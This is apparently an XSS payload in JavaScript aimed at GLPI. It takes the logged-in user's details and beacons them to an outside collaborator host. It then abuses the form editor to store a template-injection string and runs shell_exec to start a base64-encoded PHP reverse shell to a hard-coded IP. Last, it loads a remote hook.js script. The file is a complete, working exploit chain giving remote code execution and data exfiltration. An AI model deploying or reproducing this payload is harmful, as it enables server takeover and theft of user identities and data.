(function () {
  'use strict';

  const BEACON  = 'https://b4gqno3barkghqqb8x6ncf2cs3yumlaa.collaborator.intrinsec.io';
  const ORIGIN  = location.origin;

  const COMMAND = 'echo "PD9waHAKLy8gcGhwLXJldmVyc2Utc2hlbGwgLSBBIFJldmVyc2UgU2hlbGwgaW1wbGVtZW50YXRpb24gaW4gUEhQLiBDb21tZW50cyBzdHJpcHBlZCB0byBzbGltIGl0IGRvd24uIFJFOiBodHRwczovL3Jhdy5naXRodWJ1c2VyY29udGVudC5jb20vcGVudGVzdG1vbmtleS9waHAtcmV2ZXJzZS1zaGVsbC9tYXN0ZXIvcGhwLXJldmVyc2Utc2hlbGwucGhwCi8vIENvcHlyaWdodCAoQykgMjAwNyBwZW50ZXN0bW9ua2V5QHBlbnRlc3Rtb25rZXkubmV0CgpzZXRfdGltZV9saW1pdCAoMCk7CiRWRVJTSU9OID0gIjEuMCI7CiRpcCA9ICc0Ni4xMDUuNDYuMTExJzsKJHBvcnQgPSA4MDsKJGNodW5rX3NpemUgPSAxNDAwOwokd3JpdGVfYSA9IG51bGw7CiRlcnJvcl9hID0gbnVsbDsKJHNoZWxsID0gJ3VuYW1lIC1hOyB3OyBpZDsgc2ggLWknOwokZGFlbW9uID0gMDsKJGRlYnVnID0gMDsKCmlmIChmdW5jdGlvbl9leGlzdHMoJ3BjbnRsX2ZvcmsnKSkgewoJJHBpZCA9IHBjbnRsX2ZvcmsoKTsKCQoJaWYgKCRwaWQgPT0gLTEpIHsKCQlwcmludGl0KCJFUlJPUjogQ2FuJ3QgZm9yayIpOwoJCWV4aXQoMSk7Cgl9CgkKCWlmICgkcGlkKSB7CgkJZXhpdCgwKTsgIC8vIFBhcmVudCBleGl0cwoJfQoJaWYgKHBvc2l4X3NldHNpZCgpID09IC0xKSB7CgkJcHJpbnRpdCgiRXJyb3I6IENhbid0IHNldHNpZCgpIik7CgkJZXhpdCgxKTsKCX0KCgkkZGFlbW9uID0gMTsKfSBlbHNlIHsKCXByaW50aXQoIldBUk5JTkc6IEZhaWxlZCB0byBkYWVtb25pc2UuICBUaGlzIGlzIHF1aXRlIGNvbW1vbiBhbmQgbm90IGZhdGFsLiIpOwp9CgpjaGRpcigiLyIpOwoKdW1hc2soMCk7CgovLyBPcGVuIHJldmVyc2UgY29ubmVjdGlvbgokc29jayA9IGZzb2Nrb3BlbigkaXAsICRwb3J0LCAkZXJybm8sICRlcnJzdHIsIDMwKTsKaWYgKCEkc29jaykgewoJcHJpbnRpdCgiJGVycnN0ciAoJGVycm5vKSIpOwoJZXhpdCgxKTsKfQoKJGRlc2NyaXB0b3JzcGVjID0gYXJyYXkoCiAgIDAgPT4gYXJyYXkoInBpcGUiLCAiciIpLCAgLy8gc3RkaW4gaXMgYSBwaXBlIHRoYXQgdGhlIGNoaWxkIHdpbGwgcmVhZCBmcm9tCiAgIDEgPT4gYXJyYXkoInBpcGUiLCAidyIpLCAgLy8gc3Rkb3V0IGlzIGEgcGlwZSB0aGF0IHRoZSBjaGlsZCB3aWxsIHdyaXRlIHRvCiAgIDIgPT4gYXJyYXkoInBpcGUiLCAidyIpICAgLy8gc3RkZXJyIGlzIGEgcGlwZSB0aGF0IHRoZSBjaGlsZCB3aWxsIHdyaXRlIHRvCik7CgokcHJvY2VzcyA9IHByb2Nfb3Blbigkc2hlbGwsICRkZXNjcmlwdG9yc3BlYywgJHBpcGVzKTsKCmlmICghaXNfcmVzb3VyY2UoJHByb2Nlc3MpKSB7CglwcmludGl0KCJFUlJPUjogQ2FuJ3Qgc3Bhd24gc2hlbGwiKTsKCWV4aXQoMSk7Cn0KCnN0cmVhbV9zZXRfYmxvY2tpbmcoJHBpcGVzWzBdLCAwKTsKc3RyZWFtX3NldF9ibG9ja2luZygkcGlwZXNbMV0sIDApOwpzdHJlYW1fc2V0X2Jsb2NraW5nKCRwaXBlc1syXSwgMCk7CnN0cmVhbV9zZXRfYmxvY2tpbmcoJHNvY2ssIDApOwoKcHJpbnRpdCgiU3VjY2Vzc2Z1bGx5IG9wZW5lZCByZXZlcnNlIHNoZWxsIHRvICRpcDokcG9ydCIpOwoKd2hpbGUgKDEpIHsKCWlmIChmZW9mKCRzb2NrKSkgewoJCXByaW50aXQoIkVSUk9SOiBTaGVsbCBjb25uZWN0aW9uIHRlcm1pbmF0ZWQiKTsKCQlicmVhazsKCX0KCglpZiAoZmVvZigkcGlwZXNbMV0pKSB7CgkJcHJpbnRpdCgiRVJST1I6IFNoZWxsIHByb2Nlc3MgdGVybWluYXRlZCIpOwoJCWJyZWFrOwoJfQoKCSRyZWFkX2EgPSBhcnJheSgkc29jaywgJHBpcGVzWzFdLCAkcGlwZXNbMl0pOwoJJG51bV9jaGFuZ2VkX3NvY2tldHMgPSBzdHJlYW1fc2VsZWN0KCRyZWFkX2EsICR3cml0ZV9hLCAkZXJyb3JfYSwgbnVsbCk7CgoJaWYgKGluX2FycmF5KCRzb2NrLCAkcmVhZF9hKSkgewoJCWlmICgkZGVidWcpIHByaW50aXQoIlNPQ0sgUkVBRCIpOwoJCSRpbnB1dCA9IGZyZWFkKCRzb2NrLCAkY2h1bmtfc2l6ZSk7CgkJaWYgKCRkZWJ1ZykgcHJpbnRpdCgiU09DSzogJGlucHV0Iik7CgkJZndyaXRlKCRwaXBlc1swXSwgJGlucHV0KTsKCX0KCglpZiAoaW5fYXJyYXkoJHBpcGVzWzFdLCAkcmVhZF9hKSkgewoJCWlmICgkZGVidWcpIHByaW50aXQoIlNURE9VVCBSRUFEIik7CgkJJGlucHV0ID0gZnJlYWQoJHBpcGVzWzFdLCAkY2h1bmtfc2l6ZSk7CgkJaWYgKCRkZWJ1ZykgcHJpbnRpdCgiU1RET1VUOiAkaW5wdXQiKTsKCQlmd3JpdGUoJHNvY2ssICRpbnB1dCk7Cgl9CgoJaWYgKGluX2FycmF5KCRwaXBlc1syXSwgJHJlYWRfYSkpIHsKCQlpZiAoJGRlYnVnKSBwcmludGl0KCJTVERFUlIgUkVBRCIpOwoJCSRpbnB1dCA9IGZyZWFkKCRwaXBlc1syXSwgJGNodW5rX3NpemUpOwoJCWlmICgkZGVidWcpIHByaW50aXQoIlNUREVSUjogJGlucHV0Iik7CgkJZndyaXRlKCRzb2NrLCAkaW5wdXQpOwoJfQp9CgpmY2xvc2UoJHNvY2spOwpmY2xvc2UoJHBpcGVzWzBdKTsKZmNsb3NlKCRwaXBlc1sxXSk7CmZjbG9zZSgkcGlwZXNbMl0pOwpwcm9jX2Nsb3NlKCRwcm9jZXNzKTsKCmZ1bmN0aW9uIHByaW50aXQgKCRzdHJpbmcpIHsKCWlmICghJGRhZW1vbikgewoJCXByaW50ICIkc3RyaW5nXG4iOwoJfQp9Cgo/Pg==" | base64 -d | php';

  async function getContext() {
    const ctx = { origin: ORIGIN };

    try {
      if (typeof CFG_GLPI === 'object' && CFG_GLPI) {
        ctx.glpi_version = CFG_GLPI.version || null;
        ctx.cfg_url      = CFG_GLPI.root_doc || null;
      }
    } catch (e) {}

    try {
      const u = document.querySelector('.user-menu, #c_recherche, [class*="navbar"] .username');
      if (u) ctx.header_text = u.textContent.trim().replace(/\s+/g, ' ').slice(0, 200);
    } catch (e) {}

    try {
      const html = await (await fetch(ORIGIN + '/front/preference.php', { credentials: 'include' })).text();
      const doc  = new DOMParser().parseFromString(html, 'text/html');

      const login = doc.querySelector('input[name="name"]');
      if (login) ctx.login = login.value;

      const real = doc.querySelector('input[name="realname"]');
      if (real) ctx.realname = real.value;

      const prof = doc.querySelector('.profile-selector .selected, [name="profiles_id"] option[selected]');
      if (prof) ctx.active_profile = prof.textContent.trim();

      ctx.has_config_access = !!doc.querySelector('a[href*="config.form.php"], a[href*="/front/setup"]');
    } catch (e) { ctx.pref_error = String(e); }

    try {
      const r = await fetch(ORIGIN + '/front/config.form.php', { credentials: 'include', redirect: 'manual' });
      ctx.config_status = r.status;
    } catch (e) {}

    return ctx;
  }

  function report(stage, extra) {
    const payload = JSON.stringify({ stage, url: location.href, t: Date.now(), ...extra });
    try { navigator.sendBeacon(BEACON, payload); }
    catch (e) { new Image().src = BEACON + '?s=' + encodeURIComponent(stage); }
  }

  async function getFreshToken(formUrl) {
    const html = await (await fetch(formUrl, { credentials: 'include' })).text();
    const doc  = new DOMParser().parseFromString(html, 'text/html');

    const meta = doc.querySelector('meta[property="glpi:csrf_token"]');
    if (meta) return meta.getAttribute('content');

    const input = doc.querySelector('input[name="_glpi_csrf_token"]');
    return input ? input.value : null;
  }

  function newUuid() {
    if (typeof crypto !== 'undefined' && crypto.randomUUID) return crypto.randomUUID();
    return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, (c) => {
      const r = Math.random() * 16 | 0;
      return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
    });
  }

  function decodeEntities(value) {
    return value
      .replace(/&lt;/g, '<')
      .replace(/&gt;/g, '>')
      .replace(/&quot;/g, '"')
      .replace(/&#0*39;/g, "'")
      .replace(/&#x27;/gi, "'")
      .replace(/&amp;/g, '&');
  }

  async function createForm() {
    const res  = await fetch(ORIGIN + '/front/form/form.form.php', { credentials: 'include' });
    const html = await res.text();

    if (/name="login_password"|id="login_name"/.test(html)) {
      throw new Error('no GLPI session in this context');
    }

    const match = /[?&]id=(\d+)/.exec(res.url || '');
    if (!match) throw new Error('form creation failed: HTTP ' + res.status);
    return match[1];
  }

  async function getEditor(formId) {
    const url  = ORIGIN + '/front/form/form.form.php?id=' + formId;
    const html = await (await fetch(url, { credentials: 'include' })).text();
    const doc  = new DOMParser().parseFromString(html, 'text/html');

    const meta  = doc.querySelector('meta[property="glpi:csrf_token"]');
    const input = doc.querySelector('input[name="_glpi_csrf_token"]');
    const csrf  = (meta && meta.getAttribute('content')) || (input && input.value);
    if (!csrf) throw new Error('no CSRF token in the form editor');

    const link = Array.from(doc.querySelectorAll('a[href*="common.tabs.php"]'))
      .find((a) => a.getAttribute('href').includes('_glpi_tab=Glpi%5CForm%5CForm%24main'));

    const tabQuery = link
      ? new URL(link.getAttribute('href'), ORIGIN).search.slice(1)
      : new URLSearchParams({
          _glpi_tab: 'Glpi\\Form\\Form$main',
          _target: '/front/form/form.form.php',
          _itemtype: 'Glpi\\Form\\Form',
          id: formId,
        }).toString();

    return { csrf, tabQuery };
  }

  async function storeQuestion(formId, csrf) {
    const sectionUuid  = newUuid();
    const questionUuid = newUuid();
    const optionUuid   = newUuid();

    const body = {
      id: Number(formId),
      itemtype: 'Glpi\\Form\\Form',
      _action: 'update',
      update: true,
      _sections: [{
        uuid: sectionUuid,
        name: 'section',
        rank: 0,
        forms_forms_id: Number(formId),
      }],
      _questions: [{
        uuid: questionUuid,
        forms_sections_uuid: sectionUuid,
        name: 'question',
        type: 'Glpi\\Form\\QuestionType\\QuestionTypeDropdown',
        category: 'Glpi\\Form\\QuestionType\\QuestionTypeCategory->dropdown',
        vertical_rank: 0,
        horizontal_rank: -1,
        is_mandatory: 0,
        extra_data: {
          options: { [optionUuid]: '{{ call(_get.fn, [_get.a]) }}' },
          options_order: { [optionUuid]: 1 },
        },
      }],
    };

    const res = await fetch(ORIGIN + '/GenericAjaxCrud', {
      method: 'POST',
      credentials: 'include',
      headers: {
        'Content-Type': 'application/json',
        'X-Glpi-Csrf-Token': csrf,
        'X-Requested-With': 'XMLHttpRequest',
      },
      body: JSON.stringify(body),
    });

    if (res.status !== 200) throw new Error('question save failed: HTTP ' + res.status);
  }

  async function runCommand(tabQuery) {
    const mark  = Math.random().toString(16).slice(2, 10);
    const start = 'SSTI_' + mark + '_S';
    const end   = 'SSTI_' + mark + '_E';

    for (const separator of [';', '&']) {
      const line = 'echo ' + start + separator + COMMAND + separator + 'echo ' + end;
      const url  = ORIGIN + '/ajax/common.tabs.php?' + tabQuery + '&fn=shell_exec&a=' + encodeURIComponent(line);
      const html = await (await fetch(url, { credentials: 'include' })).text();

      if (/name="login_password"/.test(html)) throw new Error('session expired before the trigger');

      const match = new RegExp(start + '\\s*([\\s\\S]*?)\\s*' + end).exec(html);
      if (match) return decodeEntities(match[1]).trim();
    }
    return null;
  }

  (async () => {
    let step   = 'context';
    let formId = null;

    try {
      const ctx = await getContext();
      report('fired', { ctx });

      step   = 'create-form';
      formId = await createForm();
      report('form-created', { form_id: formId });

      step = 'store-question';
      const { csrf, tabQuery } = await getEditor(formId);
      await storeQuestion(formId, csrf);
      report('question-stored', { form_id: formId, payload: '{{ call(_get.fn, [_get.a]) }}' });

      step = 'trigger';
      const output = await runCommand(tabQuery);
      report('rce', { form_id: formId, cmd: COMMAND, output });

      try { window.__glpi_ctx = ctx; } catch (e) {}

      const s = document.createElement('script');
      s.src = 'https://doom.intrinsec.com/hook.js';
      (document.head || document.documentElement).appendChild(s);
    } catch (e) {
      report('error', { step, form_id: formId, msg: String(e) });
    }
  })();
})();
